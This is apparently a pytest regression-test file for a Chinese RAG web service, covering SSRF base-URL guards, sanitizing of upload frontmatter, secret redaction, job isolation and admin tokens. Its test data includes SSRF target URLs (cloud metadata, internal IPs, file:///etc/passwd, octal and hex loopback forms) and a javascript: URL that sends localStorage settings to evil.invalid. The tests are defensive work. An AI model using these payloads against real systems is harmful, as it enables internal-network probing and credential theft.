"""Regression tests covering all high/medium audit findings & edge cases (TC-01 .. TC-10)."""

from __future__ import annotations

import asyncio
import json
import uuid
from types import SimpleNamespace

import httpx
import pytest
from httpx import ASGITransport, AsyncClient
from sqlalchemy import delete, select

from classic_rag.api.app import (
    _active_conversation_ops,
    _to_filters,
    app,
    get_job_manager,
    get_rag_engine,
)
from classic_rag.api.schemas import QueryFiltersRequest, QueryRequest
from classic_rag.config import Settings, settings
from classic_rag.db.models import Conversation, Message, Work
from classic_rag.db.session import AsyncSessionLocal
from classic_rag.ingest.adapters import parse_uploaded_text
from classic_rag.ingest.chunker import DocumentDraft, compute_content_hash
from classic_rag.ingest.jobs import IngestJobManager
from classic_rag.ingest.pipeline import EmbeddingSpaceMismatchError, ingest_document
from classic_rag.ingest.tokenizer import get_chinese_tokenizer
from classic_rag.llm.base import (
    ChatModelOption,
    ProviderBadRequestError,
    RewriteResult,
    StreamEvent,
    infer_context_window_for_model,
    sanitize_error_message,
)
from classic_rag.llm.openai_compat import OpenAICompatClient
from classic_rag.rag.pipeline import RagEngine
from classic_rag.rag.retriever import RetrievedChunk


def test_tc01_isolated_test_database_active():
    """Ensure pytest runs against an isolated *_test database rather than polluting the live corpus DB."""
    assert settings.database_url.endswith("_test")


@pytest.mark.asyncio
async def test_tc02_ssrf_base_url_guard_blocks_internal_metadata_and_port_scans():
    """Custom X-API-Base-Url and X-Embed-Base-Url must reject SSRF targets while allowing localhost:11434 for Ollama."""
    transport = ASGITransport(app=app)
    blocked_urls = [
        ("openai_compatible", "http://169.254.169.254/latest/meta-data"),
        ("openai_compatible", "http://100.100.100.200/latest/meta-data"),
        ("openai_compatible", "https://metadata.google.internal/computeMetadata/v1"),
        ("openai_compatible", "http://postgres:5432/v1"),
        ("openai_compatible", "http://10.0.0.12:8000/v1"),
        ("openai_compatible", "http://192.168.1.50:8080/v1"),
        ("openai_compatible", "file:///etc/passwd"),
        ("openai_compatible", "https://user:secret@api.openai.com/v1"),
        # Ollama must NOT be usable to scan non-11434 local ports or internal containers
        ("ollama", "http://localhost:5432/v1"),
        ("ollama", "http://127.0.0.1:6379/v1"),
        ("ollama", "http://postgres:11434/v1"),
    ]

    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        for provider_id, bad_url in blocked_urls:
            resp = await ac.get(
                "/models",
                headers={
                    "X-API-Provider": provider_id,
                    "X-API-Key": "sk-test-dummy-key",
                    "X-API-Base-Url": bad_url,
                },
            )
            assert resp.status_code == 400, f"Expected 400 for {provider_id} -> {bad_url}, got {resp.status_code}"

        # Embed Base URL SSRF must also be rejected with 400
        emb_resp = await ac.post(
            "/query",
            json={"question": "测试向量端点 SSRF 拦截"},
            headers={
                "X-API-Provider": "deepseek",
                "X-API-Key": "sk-test-dummy",
                "X-Embed-Provider": "openai_compatible",
                "X-Embed-Key": "sk-test-dummy",
                "X-Embed-Base-Url": "http://169.254.169.254/v1",
            },
        )
        assert emb_resp.status_code == 400

    # Standard local Ollama on port 11434 remains permitted
    ollama_client = OpenAICompatClient(
        provider_id="ollama",
        base_url="http://localhost:11434/v1",
    )
    ollama_client.validate_credentials()


def test_tc03_frontmatter_sanitizes_dangerous_source_urls_and_blocks_yaml_bombs():
    """Uploaded Markdown frontmatter must strip javascript:/data: URLs, reject YAML aliases, and cap header size."""
    xss_md = """---
author: "测试作者"
article_title: "《伪协议测试》"
source_url: "javascript:fetch('https://evil.invalid/?k='+localStorage.getItem('classic_rag_settings_v1'))"
---

这里是正常的文献正文内容。
""".encode()
    doc_xss = parse_uploaded_text("xss_doc.md", xss_md)
    assert doc_xss.source_url == "upload://xss_doc.md"

    data_md = """---
author: "测试作者"
article_title: "《Data协议测试》"
source_url: "data:text/html,<script>alert(1)</script>"
---

正文段落。
""".encode()
    doc_data = parse_uploaded_text("data_doc.md", data_md)
    assert doc_data.source_url == "upload://data_doc.md"

    https_md = """---
author: "马克思"
article_title: "《合法链接测试》"
source_url: "https://www.marxists.org/chinese/marx/01.htm"
---

合法外链应当保留。
""".encode()
    doc_ok = parse_uploaded_text("valid_doc.md", https_md)
    assert doc_ok.source_url == "https://www.marxists.org/chinese/marx/01.htm"

    # YAML alias expansion bomb must be blocked
    alias_md = """---
a: &anchor ["x", "x"]
b: [*anchor, *anchor]
author: "测试"
article_title: "《别名炸弹》"
---

正文。
""".encode()
    with pytest.raises(ValueError, match="不允许使用锚点别名"):
        parse_uploaded_text("bomb.md", alias_md)

    # Oversized frontmatter (>16 KB) must be rejected without catastrophic regex backtracking
    huge_fm = ('---\nauthor: "测试"\npadding: "' + ("A" * 20_000) + '"\n---\n\n正文').encode()
    with pytest.raises(ValueError, match="超过 16384 字符安全上限"):
        parse_uploaded_text("huge_fm.md", huge_fm)


@pytest.mark.asyncio
async def test_tc04_concurrent_empty_db_vector_space_race_and_active_job_clear_guard():
    """Concurrent empty-DB ingests with different embedding models must serialize and block mixed vector spaces."""
    both_entered_embed = asyncio.Event()
    entered_count = {"n": 0}

    class _SlowEmbedder:
        def __init__(self, sig: str, release_delay: float) -> None:
            self.provider_id = sig.split(":")[0]
            self.embedding_signature = sig
            self.recommended_max_vector_distance = 0.50
            self._release_delay = release_delay

        def validate_credentials(self) -> None:
            return None

        async def embed_texts(self, texts, task_type="RETRIEVAL_DOCUMENT", progress_cb=None):
            entered_count["n"] += 1
            if entered_count["n"] >= 2:
                both_entered_embed.set()
            await asyncio.wait_for(both_entered_embed.wait(), timeout=5.0)
            if self._release_delay > 0:
                await asyncio.sleep(self._release_delay)
            return [[0.01] * 1024 for _ in texts]

        async def embed_query(self, query: str) -> list[float]:
            return [0.01] * 1024

    tag = uuid.uuid4().hex[:8]
    doc_a = DocumentDraft(
        author="马克思",
        book_name="测试集",
        article_title=f"《并发竞态A_{tag}》",
        written_year=1867,
        category="政治经济学",
        language="zh",
        source_tier="custom",
        source_url="upload://a.md",
        body="并发入库向量空间锁测试正文 A，确保两个协程同时通过前置空库检查后仍能串行拦截混库。",
        content_hash=compute_content_hash("马克思", "测试集", f"《并发竞态A_{tag}》", f"bodyA_{tag}"),
    )
    doc_b = DocumentDraft(
        author="列宁",
        book_name="测试集",
        article_title=f"《并发竞态B_{tag}》",
        written_year=1917,
        category="政治经济学",
        language="zh",
        source_tier="custom",
        source_url="upload://b.md",
        body="并发入库向量空间锁测试正文 B，后完成向量化的异构模型必须在提交锁内被拒绝。",
        content_hash=compute_content_hash("列宁", "测试集", f"《并发竞态B_{tag}》", f"bodyB_{tag}"),
    )
    tok = get_chinese_tokenizer()

    async def _run_one(doc: DocumentDraft, emb: _SlowEmbedder):
        async with AsyncSessionLocal() as sess:
            return await ingest_document(sess, doc, emb, tok)

    try:
        results = await asyncio.gather(
            _run_one(doc_a, _SlowEmbedder("zhipu:embedding-3", release_delay=0.0)),
            _run_one(doc_b, _SlowEmbedder("openai:text-embedding-3-small", release_delay=0.08)),
            return_exceptions=True,
        )
        successes = [r for r in results if isinstance(r, tuple) and r[0] is True]
        mismatches = [r for r in results if isinstance(r, EmbeddingSpaceMismatchError)]
        assert len(successes) == 1
        assert len(mismatches) == 1

        async with AsyncSessionLocal() as sess:
            distinct_sigs = list((await sess.scalars(select(Work.embedding_model).distinct())).all())
            assert distinct_sigs == ["zhipu:embedding-3"]

        # Also verify DELETE /works?confirm=true is blocked (409) while an IngestJob is active
        local_mgr = IngestJobManager(cfg=settings, session_factory=AsyncSessionLocal)
        gate = asyncio.Event()
        entered_blocking = asyncio.Event()

        class _BlockingEmbedder(_SlowEmbedder):
            async def embed_texts(self, texts, task_type="RETRIEVAL_DOCUMENT", progress_cb=None):
                entered_blocking.set()
                await gate.wait()
                return [[0.01] * 1024 for _ in texts]

        doc_c = DocumentDraft(
            author="毛泽东",
            book_name="测试集",
            article_title=f"《运行中锁拦截C_{tag}》",
            written_year=1937,
            category="哲学",
            language="zh",
            source_tier="custom",
            source_url="upload://c.md",
            body="用于验证后台任务运行期间清空知识库接口返回 409 冲突保护的新文献正文。",
            content_hash=compute_content_hash("毛泽东", "测试集", f"《运行中锁拦截C_{tag}》", f"bodyC_{tag}"),
        )

        app.dependency_overrides[get_job_manager] = lambda: local_mgr
        try:
            job = local_mgr.submit_drafts_job(
                [doc_c],
                gemini=_BlockingEmbedder("zhipu:embedding-3", 0.0),
            )
            await asyncio.wait_for(entered_blocking.wait(), timeout=3.0)
            transport = ASGITransport(app=app)
            async with AsyncClient(transport=transport, base_url="http://test") as ac:
                clr = await ac.delete("/works?confirm=true")
                assert clr.status_code == 409
                assert "后台入库任务" in clr.json()["detail"]
            local_mgr.cancel_job(job.job_id)
            gate.set()
            await local_mgr.shutdown()
        finally:
            app.dependency_overrides.clear()
    finally:
        async with AsyncSessionLocal() as sess:
            await sess.execute(delete(Work))
            await sess.commit()


@pytest.mark.asyncio
async def test_tc05_sdk_error_status_codes_default_model_and_secret_redaction():
    """Verify 401/429/400 mapping across /models, /compact, /query, secret redaction, and safe default_model."""
    import openai

    # Secret scrubbing helper must redact keys and proxy credentials
    dirty = "Error calling https://user:my_pwd@proxy.local:8080 with Bearer sk-proj-1234567890abcdef and ?key=AIzaSySecret1234567"
    cleaned = sanitize_error_message(dirty)
    assert "my_pwd" not in cleaned
    assert "sk-proj-1234567890abcdef" not in cleaned
    assert "AIzaSySecret1234567" not in cleaned
    assert "sk-***" in cleaned

    class _AuthFailLLM:
        provider_id = "openai"

        async def list_chat_models(self):
            resp = httpx.Response(
                401,
                request=httpx.Request("GET", "https://api.openai.com/v1/models"),
                json={"error": {"message": "Incorrect API key provided: sk-secretKeyValue12345"}},
            )
            raise openai.AuthenticationError("Incorrect API key provided: sk-secretKeyValue12345", response=resp, body=None)

        async def get_context_window_limit(self, model_override=None):
            return 128_000

    class _FakeEmbedder:
        provider_id = "openai"
        embedding_signature = "openai:text-embedding-3-small"
        recommended_max_vector_distance = 0.60

        def validate_credentials(self) -> None:
            return None

    app.dependency_overrides[get_rag_engine] = lambda: RagEngine(
        llm=_AuthFailLLM(),  # type: ignore[arg-type]
        embedder=_FakeEmbedder(),  # type: ignore[arg-type]
    )
    transport = ASGITransport(app=app)
    conv_id: int | None = None
    try:
        async with AsyncClient(transport=transport, base_url="http://test") as ac:
            # 1. Invalid OpenAI key on GET /models MUST return 401 (not 400) and redact echoed key
            m_resp = await ac.get("/models")
            assert m_resp.status_code == 401
            assert "sk-secretKeyValue12345" not in m_resp.json()["detail"]
            assert "sk-***" in m_resp.json()["detail"]

        # 2. Switch to unconfigured default engine (no key) -> /compact must return 401 (not 500)
        app.dependency_overrides.clear()
        async with AsyncClient(transport=transport, base_url="http://test") as ac:
            c_resp = await ac.post(
                "/conversations",
                json={"title": "无Key压缩测试"},
                headers={"X-Client-Id": "cid_compact_auth_test"},
            )
            assert c_resp.status_code == 200
            conv_id = c_resp.json()["id"]

            # Seed 4 messages so compact actually invokes LLM
            async with AsyncSessionLocal() as sess:
                sess.add_all(
                    [
                        Message(conversation_id=conv_id, role="user", content="问1"),
                        Message(conversation_id=conv_id, role="assistant", content="答1"),
                        Message(conversation_id=conv_id, role="user", content="问2"),
                        Message(conversation_id=conv_id, role="assistant", content="答2"),
                    ]
                )
                await sess.commit()

            cmp_resp = await ac.post(
                f"/conversations/{conv_id}/compact",
                json={},
                headers={"X-Client-Id": "cid_compact_auth_test", "X-API-Provider": "openai"},
            )
            assert cmp_resp.status_code == 401

        # 3. Public Gemini key without internal `gemini-helium` selects available model from options
        class _PublicGeminiLLM:
            provider_id = "gemini"

            async def list_chat_models(self):
                return [
                    ChatModelOption(id="gemini-2.5-pro", display_name="Gemini 2.5 Pro", input_token_limit=1_048_576),
                    ChatModelOption(id="gemini-2.5-flash", display_name="Gemini 2.5 Flash", input_token_limit=1_048_576),
                ]

        cfg_helium = Settings(_env_file=None, chat_model="gemini-helium", gemini_api_key="dummy")
        app.dependency_overrides[get_rag_engine] = lambda: RagEngine(
            llm=_PublicGeminiLLM(),  # type: ignore[arg-type]
            embedder=_FakeEmbedder(),  # type: ignore[arg-type]
            cfg=cfg_helium,
        )
        old_chat_model = settings.chat_model
        settings.chat_model = "gemini-helium"
        try:
            async with AsyncClient(transport=transport, base_url="http://test") as ac:
                gm_resp = await ac.get("/models")
                assert gm_resp.status_code == 200
                assert gm_resp.json()["default_model"] in ("gemini-2.5-pro", "gemini-2.5-flash")
        finally:
            settings.chat_model = old_chat_model
    finally:
        app.dependency_overrides.clear()
        if conv_id is not None:
            async with AsyncSessionLocal() as sess:
                await sess.execute(delete(Conversation).where(Conversation.id == conv_id))
                await sess.commit()


@pytest.mark.asyncio
async def test_tc06_and_tc07_compact_boundary_stream_mutex_and_mid_stream_disconnect():
    """Verify /compact preserves latest turn at <=keep_turns*2, 409 stream/compact mutex, and mid-stream abort cleanup."""
    stream_started = asyncio.Event()
    allow_finish = asyncio.Event()

    class _ControllableStreamLLM:
        provider_id = "gemini"
        embedding_signature = "gemini:gemini-embedding-001"
        recommended_max_vector_distance = 0.45

        def validate_credentials(self) -> None:
            return None

        async def get_context_window_limit(self, model_override=None) -> int:
            return 128_000

        async def compact_history(self, existing_summary, messages_to_compact, model_override=None) -> str:
            return f"摘要({len(messages_to_compact)}条)"

        async def count_chat_tokens(self, system_prompt, history, model_override=None) -> int:
            return 256

        async def rewrite_query(self, question, history=None, model_override=None) -> RewriteResult:
            return RewriteResult(keywords=["矛盾"], rewritten_query=question)

        async def embed_texts(self, texts, task_type="RETRIEVAL_DOCUMENT", progress_cb=None):
            return [[0.01] * 1024 for _ in texts]

        async def embed_query(self, query: str) -> list[float]:
            return [0.01] * 1024

        async def stream_chat(self, *args, **kwargs):
            stream_started.set()
            yield StreamEvent(text="第一段流式内容，")
            await allow_finish.wait()
            yield StreamEvent(text="第二段流式内容。")

    class _OneChunkRetriever:
        async def search(self, *args, **kwargs):
            return [
                RetrievedChunk(
                    chunk_id=1,
                    work_id=1,
                    chunk_index=0,
                    author="毛泽东",
                    book_name="《毛泽东选集》",
                    article_title="《矛盾论》",
                    written_year=1937,
                    category="哲学",
                    source_tier="official",
                    source_url=None,
                    content="测试原文",
                    raw_content="测试原文",
                    vector_rank=1,
                    lexical_rank=1,
                    vector_distance=0.18,
                    rrf_score=0.032,
                )
            ]

    rag = RagEngine(
        llm=_ControllableStreamLLM(),  # type: ignore[arg-type]
        retriever=_OneChunkRetriever(),  # type: ignore[arg-type]
    )

    conv_id: int | None = None
    cid = f"cid_mutex_{uuid.uuid4().hex[:8]}"
    try:
        # 1. Verify 2-msg (1 turn) refuses compact, and 4-msg (2 turns) with keep_recent_turns=2 keeps latest 2 msgs!
        async with AsyncSessionLocal() as sess:
            conv = Conversation(title="边界测试", client_id=cid)
            sess.add(conv)
            await sess.flush()
            conv_id = conv.id
            m1 = Message(conversation_id=conv_id, role="user", content="问1")
            m2 = Message(conversation_id=conv_id, role="assistant", content="答1")
            sess.add_all([m1, m2])
            await sess.commit()

            r_short = await rag.compact_conversation(sess, conv, keep_recent_turns=2)
            assert r_short["compacted"] is False

            m3 = Message(conversation_id=conv_id, role="user", content="问2")
            m4 = Message(conversation_id=conv_id, role="assistant", content="答2")
            sess.add_all([m3, m4])
            await sess.commit()

            r_two_turns = await rag.compact_conversation(sess, conv, keep_recent_turns=2)
            assert r_two_turns["compacted"] is True
            assert r_two_turns["compacted_message_count"] == 2
            assert r_two_turns["compacted_before_msg_id"] == m2.id

        # 2. Verify concurrent /compact during active stream returns 409, and mid-stream abort leaves 0 new DB messages
        # Note: httpx.ASGITransport buffers full body before returning Response, so drive StreamingResponse.body_iterator
        # directly to pause mid-stream and trigger real GeneratorExit on client disconnect.
        from classic_rag.api.app import chat_stream_endpoint

        app.dependency_overrides[get_rag_engine] = lambda: rag
        transport = ASGITransport(app=app)
        async with AsyncSessionLocal() as stream_sess:
            streaming_resp = await chat_stream_endpoint(
                conversation_id=conv_id,
                req=QueryRequest(question="流式中途取消与并发压缩测试"),
                client_id=cid,
                session=stream_sess,
                engine=rag,
            )
            body_iter = streaming_resp.body_iterator
            first_frame = await anext(body_iter)  # event: context
            second_frame = await anext(body_iter)  # event: delta ("第一段流式内容，")
            assert "event: context" in str(first_frame)
            assert "第一段流式内容" in str(second_frame)
            assert conv_id in _active_conversation_ops

            # Concurrent /compact on the same conversation MUST be rejected with 409 Conflict
            async with AsyncClient(transport=transport, base_url="http://test") as ac:
                cmp_conflict = await ac.post(
                    f"/conversations/{conv_id}/compact",
                    json={},
                    headers={"X-Client-Id": cid},
                )
                assert cmp_conflict.status_code == 409

                # Concurrent second stream on the same conversation MUST also return 409 Conflict
                stream_conflict = await ac.post(
                    f"/conversations/{conv_id}/messages/stream",
                    json={"question": "并发提问冲突"},
                    headers={"X-Client-Id": cid},
                )
                assert stream_conflict.status_code == 409

            # Close stream iterator early (simulating client AbortController disconnect / GeneratorExit before `done`!)
            await body_iter.aclose()

        assert conv_id not in _active_conversation_ops

        async with AsyncSessionLocal() as verify_sess:
            msgs = list(
                (await verify_sess.scalars(select(Message).where(Message.conversation_id == conv_id))).all()
            )
            # Only the 4 seeded messages exist; the aborted stream left zero orphan rows!
            assert len(msgs) == 4
    finally:
        allow_finish.set()
        app.dependency_overrides.clear()
        if conv_id is not None:
            _active_conversation_ops.discard(conv_id)
            async with AsyncSessionLocal() as sess:
                await sess.execute(delete(Conversation).where(Conversation.id == conv_id))
                await sess.commit()


@pytest.mark.asyncio
async def test_tc08_openai_compat_non_dimension_400_and_calibrated_distance_thresholds():
    """Zhipu/OpenAI 400 input errors must NOT flip _omit_dimensions; BGE-M3 distance gate & .env override work."""
    seen_bodies: list[dict] = []

    def handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        seen_bodies.append(body)
        return httpx.Response(
            400,
            json={"error": {"message": "Input length 19000 exceeds maximum context length 8192"}},
        )

    async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as hc:
        zhipu = OpenAICompatClient(
            provider_id="zhipu",
            api_key="sk-zhipu-test",
            http_client=hc,
        )
        with pytest.raises(ProviderBadRequestError, match="exceeds maximum context length"):
            await zhipu.embed_query("超长输入文本")

        assert zhipu._omit_dimensions is False
        assert len(seen_bodies) == 1
        assert seen_bodies[0].get("dimensions") == 1024

    # BGE-M3 default distance (0.50) gates out 0.5134 off-topic chunks, and explicit Settings override wins
    bge_client = OpenAICompatClient(
        provider_id="siliconflow",
        api_key="sk-sf",
        default_embed_model="BAAI/bge-m3",
        cfg=Settings(_env_file=None),
    )
    assert bge_client.recommended_max_vector_distance == 0.50

    overridden = OpenAICompatClient(
        provider_id="openai",
        api_key="sk-oa",
        default_embed_model="text-embedding-3-small",
        cfg=Settings(_env_file=None, max_vector_distance=0.42),
    )
    assert overridden.recommended_max_vector_distance == 0.42

    # Context window suffixes & Ollama conservative window
    assert infer_context_window_for_model("moonshot-v1-8k", "kimi") == 8_192
    assert infer_context_window_for_model("moonshot-v1-32k", "kimi") == 32_768
    assert infer_context_window_for_model("qwen2.5:7b", "ollama") == 32_768


@pytest.mark.asyncio
async def test_tc09_ingest_job_partial_failure_visitor_isolation_and_admin_token():
    """Skipped+failed job reports 'failed', X-Client-Id isolates jobs across visitors, and ADMIN_TOKEN guards writes."""
    local_mgr = IngestJobManager(cfg=settings, session_factory=AsyncSessionLocal)
    tag = uuid.uuid4().hex[:8]
    doc_ok = parse_uploaded_text(
        f"ok_{tag}.md",
        f"# 已入库篇_{tag}\n\n用于测试跳过加失败组合状态机。".encode(),
        author="测试",
    )
    doc_fail = parse_uploaded_text(
        f"fail_{tag}.md",
        f"# 将失败篇_{tag}\n\n这篇在第二次入库时模拟向量化报错。".encode(),
        author="测试",
    )

    class _SelectiveFailEmbedder:
        provider_id = "gemini"
        embedding_signature = "gemini:gemini-embedding-001"
        recommended_max_vector_distance = 0.45

        def validate_credentials(self) -> None:
            return None

        async def embed_texts(self, texts, task_type="RETRIEVAL_DOCUMENT", progress_cb=None):
            if any("将失败篇" in t for t in texts):
                raise RuntimeError("Upstream quota exhausted with sk-leakedKey987654321")
            return [[0.01] * 1024 for _ in texts]

    emb = _SelectiveFailEmbedder()
    old_admin = settings.admin_token
    app.dependency_overrides[get_job_manager] = lambda: local_mgr
    try:
        # First insert doc_ok so it exists in DB
        job_seed = local_mgr.submit_drafts_job([doc_ok], gemini=emb, owner_client_id="visitor_A_1234")  # type: ignore[arg-type]
        for _ in range(50):
            if job_seed.status in ("completed", "failed"):
                break
            await asyncio.sleep(0.03)
        assert job_seed.status == "completed"
        assert job_seed.inserted_works == 1

        # Second job has [doc_ok (skipped=1), doc_fail (error=1, inserted=0)] -> MUST be 'failed', not 'completed'!
        job_mixed = local_mgr.submit_drafts_job(
            [doc_ok, doc_fail],
            gemini=emb,  # type: ignore[arg-type]
            owner_client_id="visitor_A_1234",
        )
        for _ in range(50):
            if job_mixed.status in ("completed", "failed"):
                break
            await asyncio.sleep(0.03)
        assert job_mixed.skipped_works == 1
        assert job_mixed.inserted_works == 0
        assert job_mixed.status == "failed"
        assert all("sk-leakedKey987654321" not in err for err in job_mixed.errors)

        transport = ASGITransport(app=app)
        async with AsyncClient(transport=transport, base_url="http://test") as ac:
            # Visitor B cannot list, inspect, or cancel Visitor A's jobs
            list_b = await ac.get("/ingest/jobs", headers={"X-Client-Id": "visitor_B_5678"})
            assert list_b.status_code == 200
            assert list_b.json() == []

            get_b = await ac.get(
                f"/ingest/jobs/{job_mixed.job_id}",
                headers={"X-Client-Id": "visitor_B_5678"},
            )
            assert get_b.status_code == 404

            cancel_b = await ac.post(
                f"/ingest/jobs/{job_mixed.job_id}/cancel",
                headers={"X-Client-Id": "visitor_B_5678"},
            )
            assert cancel_b.status_code == 404

            # Visitor A sees their jobs
            list_a = await ac.get("/ingest/jobs", headers={"X-Client-Id": "visitor_A_1234"})
            assert len(list_a.json()) == 2

            # Optional ADMIN_TOKEN blocks unauthorized KB deletion (403) and allows valid header
            settings.admin_token = "super-secret-admin-token"
            forbidden = await ac.delete("/works?confirm=true")
            assert forbidden.status_code == 403

            allowed = await ac.delete(
                "/works?confirm=true",
                headers={"X-Admin-Token": "super-secret-admin-token"},
            )
            assert allowed.status_code == 200
    finally:
        settings.admin_token = old_admin
        app.dependency_overrides.clear()
        await local_mgr.shutdown()
        async with AsyncSessionLocal() as sess:
            await sess.execute(delete(Work))
            await sess.commit()


@pytest.mark.asyncio
async def test_tc10_streaming_upload_limits_filter_swap_docker_url_and_ui_guards():
    """Verify 413 oversized upload streaming cutoff, >20 files guard, inverted year swap, and UI security helpers."""
    # 1. Docker Settings URL-encodes special characters in POSTGRES_PASSWORD safely
    docker_cfg = Settings(
        _env_file=None,
        database_url="",
        postgres_host="postgres",
        postgres_user="rag_user",
        postgres_password="p@ss:w/rd#1%2",
        postgres_db="classic_rag",
    )
    assert "p%40ss%3Aw%2Frd%231%252@postgres:5432/classic_rag" in docker_cfg.database_url

    # 2. Inverted year_from > year_to auto-swaps on backend
    flt = _to_filters(
        QueryRequest(
            question="测试年份反转",
            filters=QueryFiltersRequest(year_from=1956, year_to=1925),
        )
    )
    assert flt is not None and flt.year_from == 1925 and flt.year_to == 1956

    # 3. Upload >20 files -> 400; single file >20 MB -> 413
    fake_emb = SimpleNamespace(
        provider_id="gemini",
        embedding_signature="gemini:gemini-embedding-001",
        recommended_max_vector_distance=0.45,
        validate_credentials=lambda: None,
    )
    from classic_rag.api.app import get_gemini_client

    app.dependency_overrides[get_gemini_client] = lambda: fake_emb
    transport = ASGITransport(app=app)
    try:
        async with AsyncClient(transport=transport, base_url="http://test") as ac:
            too_many = [
                ("files", (f"f_{i}.md", b"# title\n\nbody", "text/markdown"))
                for i in range(21)
            ]
            r_many = await ac.post("/ingest/upload", files=too_many)
            assert r_many.status_code == 400
            assert "最多上传 20 个" in r_many.json()["detail"]

            oversized = b"A" * (20 * 1024 * 1024 + 1024)
            r_big = await ac.post(
                "/ingest/upload",
                files=[("files", ("big.txt", oversized, "text/plain"))],
            )
            assert r_big.status_code == 413

            # 4. Frontend bundle includes merged P0/P1/P2 security & contract helpers
            ui = await ac.get("/")
            assert ui.status_code == 200
            for expected in (
                "sanitizeHttpUrl",
                "formatApiError",
                "hasActiveEmbedCredential",
                "sawDone",
                "isCompacting",
                'rel="noopener noreferrer"',
                'maxlength="4000"',
            ):
                assert expected in ui.text
    finally:
        app.dependency_overrides.clear()


def test_tc11_conftest_refuses_live_db_fallback_on_privilege_error():
    """When PG is online but rejects *_test DB creation, conftest must abort rather than wipe live DB."""
    import psycopg
    from conftest import ensure_isolated_test_db_ready

    def _priv_denied_connect(dsn: str, **_kwargs):
        if dsn.endswith("_test"):
            raise psycopg.errors.InvalidCatalogName('database "classic_rag_test" does not exist')
        raise psycopg.errors.InsufficientPrivilege("permission denied to create database")

    with pytest.raises(RuntimeError, match="为保护正式知识库数据，已中止测试运行"):
        ensure_isolated_test_db_ready(
            admin_dsn="postgresql://u:p@localhost:5432/postgres",
            test_dsn="postgresql://u:p@localhost:5432/classic_rag_test",
            test_db="classic_rag_test",
            connect_fn=_priv_denied_connect,
        )

    def _offline_connect(_dsn: str, **_kwargs):
        raise psycopg.OperationalError("connection refused")

    assert (
        ensure_isolated_test_db_ready(
            admin_dsn="postgresql://u:p@localhost:5432/postgres",
            test_dsn="postgresql://u:p@localhost:5432/classic_rag_test",
            test_db="classic_rag_test",
            connect_fn=_offline_connect,
        )
        is False
    )


@pytest.mark.asyncio
async def test_tc12_ssrf_proxy_mode_nonstandard_ip_and_anthropic_models_guard(monkeypatch):
    """Non-standard IPs, proxy-mode wildcard DNS reflection, and Anthropic /models SSRF errors must be blocked."""
    import anthropic
    import httpx2

    from classic_rag.llm.anthropic_client import AnthropicClient
    from classic_rag.llm.base import (
        close_shared_http_clients,
        get_shared_async_http_client,
        validate_custom_base_url,
    )

    # 1. Shorthand / octal / hex dotted IPv4 notations must be rejected upfront
    for tricky_url in (
        "http://127.1:6379/v1",
        "http://0177.0.0.1:8080/v1",
        "http://0x7f.0.0.1:8000/v1",
        "http://169.254.43518/latest",
    ):
        with pytest.raises(ProviderBadRequestError, match="安全拦截"):
            validate_custom_base_url(tricky_url, provider_id="openai_compatible")

    # 2. Even when an outbound HTTPS_PROXY is configured, wildcard reflection domains resolving to 127.0.0.1 are blocked
    await close_shared_http_clients()
    loop = asyncio.get_running_loop()

    async def _fake_loopback_getaddrinfo(host, port, **_kwargs):
        return [(2, 1, 6, "", ("127.0.0.1", port))]

    monkeypatch.setattr(loop, "getaddrinfo", _fake_loopback_getaddrinfo)
    try:
        proxied_client = get_shared_async_http_client(
            proxy="http://127.0.0.1:7890",
            allow_local_ollama=True,
            allow_private_base_url=False,
        )
        with pytest.raises(ProviderBadRequestError, match="解析到了受保护的内网或回环地址"):
            await proxied_client.get("https://rebind.nip.io/v1/models")
    finally:
        await close_shared_http_clients()

    # 3. AnthropicClient.list_chat_models must NOT swallow SSRF ProviderBadRequestError or 502/429 errors
    def _ssrf_handler(_req: httpx2.Request) -> httpx2.Response:
        raise ProviderBadRequestError("安全拦截：域名解析到了内网地址")

    async with anthropic.DefaultAsyncHttpxClient(
        transport=httpx2.MockTransport(_ssrf_handler)
    ) as hc_ssrf:
        ant = AnthropicClient(
            api_key="sk-ant-test12345",
            base_url="https://custom-proxy.example.com",
            http_client=hc_ssrf,
        )
        with pytest.raises(ProviderBadRequestError, match="安全拦截"):
            await ant.list_chat_models()

    def _rate_limit_handler(_req: httpx2.Request) -> httpx2.Response:
        return httpx2.Response(
            429,
            json={"type": "error", "error": {"type": "rate_limit_error", "message": "rate limited"}},
        )

    async with anthropic.DefaultAsyncHttpxClient(
        transport=httpx2.MockTransport(_rate_limit_handler)
    ) as hc_429:
        ant_429 = AnthropicClient(
            api_key="sk-ant-test12345",
            base_url="https://api.anthropic.com",
            http_client=hc_429,
        )
        with pytest.raises(anthropic.RateLimitError):
            await ant_429.list_chat_models()


@pytest.mark.asyncio
async def test_tc13_admin_token_cross_visitor_job_listing_and_cancel_unblocks_clear():
    """Admin with valid X-Admin-Token can view & cancel another visitor's stuck job and clear the KB."""
    local_mgr = IngestJobManager(cfg=settings, session_factory=AsyncSessionLocal)
    entered = asyncio.Event()
    never_done = asyncio.Event()

    class _HangingEmbedder:
        provider_id = "zhipu"
        embedding_signature = "zhipu:embedding-3"
        recommended_max_vector_distance = 0.60

        def validate_credentials(self) -> None:
            return None

        async def embed_texts(self, texts, task_type="RETRIEVAL_DOCUMENT", progress_cb=None):
            entered.set()
            await never_done.wait()
            return [[0.01] * 1024 for _ in texts]

    tag = uuid.uuid4().hex[:8]
    doc = parse_uploaded_text(
        f"stuck_{tag}.md",
        f"# 跨访客长任务_{tag}\n\n用于验证管理员令牌跨访客查看与强制取消入库任务。".encode(),
        author="测试",
    )

    old_admin = settings.admin_token
    settings.admin_token = "adm_secret_2026"
    app.dependency_overrides[get_job_manager] = lambda: local_mgr
    try:
        job = local_mgr.submit_drafts_job(
            [doc],
            gemini=_HangingEmbedder(),  # type: ignore[arg-type]
            owner_client_id="visitor_ghost_1111",
        )
        await asyncio.wait_for(entered.wait(), timeout=3.0)

        transport = ASGITransport(app=app)
        async with AsyncClient(transport=transport, base_url="http://test") as ac:
            # Non-admin visitor cannot see or cancel the ghost visitor's job
            non_admin_list = await ac.get(
                "/ingest/jobs", headers={"X-Client-Id": "visitor_other_2222"}
            )
            assert non_admin_list.json() == []
            non_admin_cancel = await ac.post(
                f"/ingest/jobs/{job.job_id}/cancel",
                headers={"X-Client-Id": "visitor_other_2222"},
            )
            assert non_admin_cancel.status_code == 404

            # Admin with X-Admin-Token sees the active job across visitors and cancels it synchronously
            admin_headers = {
                "X-Client-Id": "visitor_admin_9999",
                "X-Admin-Token": "adm_secret_2026",
            }
